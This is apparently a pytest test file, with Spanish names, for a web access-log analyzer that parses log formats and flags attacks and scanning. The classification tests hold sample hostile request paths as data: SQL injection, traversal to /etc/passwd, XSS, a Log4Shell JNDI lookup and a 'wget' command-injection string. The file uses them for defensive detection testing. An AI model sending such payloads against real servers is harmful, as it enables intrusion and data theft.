"""Tests del analizador de logs de acceso web."""

import io
import json
import time

import pytest

from app import app, limiter
from categories.utilidades import log_web


def _linea(ruta: str = "/", ip: str = "198.51.100.7", estado: int = 200, metodo: str = "GET", agente: str = "Mozilla/5.0") -> str:
    return f'{ip} - - [22/Dec/2026:10:00:00 +0100] "{metodo} {ruta} HTTP/1.1" {estado} 512 "-" "{agente}"'


def _analizar(*lineas: str) -> dict:
    return log_web.analizar("\n".join(lineas).encode())


@pytest.mark.parametrize("linea", [
    _linea("/a"),
    '198.51.100.7 - - [22/Dec/2026:10:00:00 +0100] "GET /a HTTP/1.1" 200 512',
    "web.example:443 " + _linea("/a"),
    json.dumps({"ts": 1782000000.5, "request": {"remote_ip": "198.51.100.7", "method": "GET", "uri": "/a", "headers": {"User-Agent": ["x"]}}, "status": 200, "size": 512}),
], ids=["combined", "common", "conSitio", "caddy"])
def test_formatos(linea):
    entrada = log_web.interpretarLinea(linea)

    assert (entrada.ip, entrada.metodo, entrada.ruta, entrada.estado, entrada.bytes) == ("198.51.100.7", "GET", "/a", 200, 512)
    assert entrada.fecha is not None


@pytest.mark.parametrize("ruta, ataque", [
    ("/p?id=1%20UNION%20SELECT%20a,b", "Inyeccion SQL"), ("/p?id=1'+or+'1'='1", "Inyeccion SQL"), ("/p?id=1;sleep(5)", "Inyeccion SQL"),
    ("/../../etc/passwd", "Salto de directorio"), ("/%252e%252e%252f%252e%252e%252fx", "Salto de directorio"),
    ("/?q=%3Cscript%3Ealert(1)", "XSS"), ("/?x=${jndi:ldap://a}", "Log4Shell"), ("/c?h=1;wget+http://a", "Ejecucion de comandos"),
    ("/.env", "Archivo sensible"), ("/.git/config", "Archivo sensible"), ("/copia.sql", "Archivo sensible"),
    ("/wp-login.php", "Busqueda de paneles"), ("/phpMyAdmin/index.php", "Busqueda de paneles"),
])
def test_clasificaAtaques(ruta, ataque):
    assert log_web.clasificarAtaque(ruta) == ataque


@pytest.mark.parametrize("ruta", [
    "/", "/index.html?utm_source=news&id=12", "/blog/union-europea-y-seleccion", "/static/app.js?v=1.2", "/buscar?q=tom+or+jerry",
    "/entorno/environment", "/a/../b", "/tienda?cat=ls;color=rojo", "/api/users/12?select=name", "/fotos/git-guia",
])
def test_rutasNormalesNoSonAtaques(ruta):
    assert log_web.clasificarAtaque(ruta) is None


def test_log4shellEnElAgente():
    assert log_web.clasificarAtaque("/", "${jndi:ldap://x/a}") == "Log4Shell"


def test_destacaLosAtaquesConRespuesta200():
    resultado = _analizar(_linea("/wp-login.php", estado=404), _linea("/.git/x", estado=404), _linea("/.env"), _linea("/"))

    assert resultado["ataques"][0] == {"ip": "198.51.100.7", "ataque": "Archivo sensible", "intentos": 2, "aceptadas": 1, "ejemplo": "/.env"}
    assert "recibieron un 200: 1." in resultado["avisos"][0]


def test_avisosDeFuerzaBrutaYEscaneo():
    resultado = _analizar(
        *[_linea("/login", metodo="POST", estado=200)] * 25, *(_linea(f"/x{n}", ip="203.0.113.9", estado=404, agente="Nikto/2.5") for n in range(40)), _linea("/", estado=502),
    )
    avisos = " | ".join(resultado["avisos"])

    assert "198.51.100.7 hizo 25 intentos en /login" in avisos
    assert "203.0.113.9 recibio 40 errores 404" in avisos
    assert "error del servidor (5xx): 1" in avisos
    assert resultado["herramientasDeEscaneo"] == [{"ip": "203.0.113.9", "herramienta": "nikto", "peticiones": 40}]


def test_lineasRarasNoRompen():
    resultado = _analizar(
        '1.2.3.4 - - [22/Dec/2026:10:00:00 +0100] "\\x16\\x03\\x01" 400 150 "-" "-"', "basura", '{"request": 3}', '{"a":', "{" * 5000,
        '1.2.3.4 - - [fecha que no es valida] "GET / HTTP/1.1" 200 - "-" "-"',
    )

    assert resultado["lineasReconocidas"] == 2
    assert resultado["lineas"] == 6


@pytest.mark.parametrize("datos, mensaje", [(b"", "Sube o pega"), (b" \n ", "Sube o pega"), (b"hola\nadios", "Ninguna linea"), (b"\x1f\x8b\x08abc", "comprimido")])
def test_entradasNoValidas(datos, mensaje):
    with pytest.raises(ValueError, match=mensaje):
        log_web.analizar(datos)


@pytest.mark.parametrize("linea", [
    _linea("/" + "a" * 8000), _linea("/?q=" + "union " * 1300), _linea("/" + "../" * 2500), _linea("/?" + "%25" * 2600), _linea("/?q=" + "' " * 4000),
    '1.2.3.4 - - [22/Dec/2026:10:00:00 +0100] "' + "\\" * 8000, "a." * 4000, _linea("/?q=" + "or 1" * 2000), _linea("/?q=" + "< " * 4000),
], ids=range(9))
def test_lineasHostilesSonRapidas(linea):
    inicio = time.perf_counter()
    try:
        _analizar(*[linea] * 20)
    except ValueError:
        pass
    assert time.perf_counter() - inicio < 2


def test_logGrandeEsRapido():
    inicio = time.perf_counter()
    assert _analizar(*[_linea("/producto?id=12&color=rojo")] * 50_000)["lineasReconocidas"] == 50_000
    assert time.perf_counter() - inicio < 15


@pytest.mark.parametrize("datos", [{"texto": _linea("/.env")}, {"archivo": (io.BytesIO(_linea("/.env").encode()), "access.log")}], ids=["pegado", "subido"])
def test_ruta(datos):
    with app.app_context():
        limiter.reset()
    respuesta = app.test_client().post("/utilidades/api/analizar-log-web", data=datos)

    assert respuesta.status_code == 200
    assert respuesta.get_json()["ataquesPorTipo"] == [{"ataque": "Archivo sensible", "peticiones": 1}]
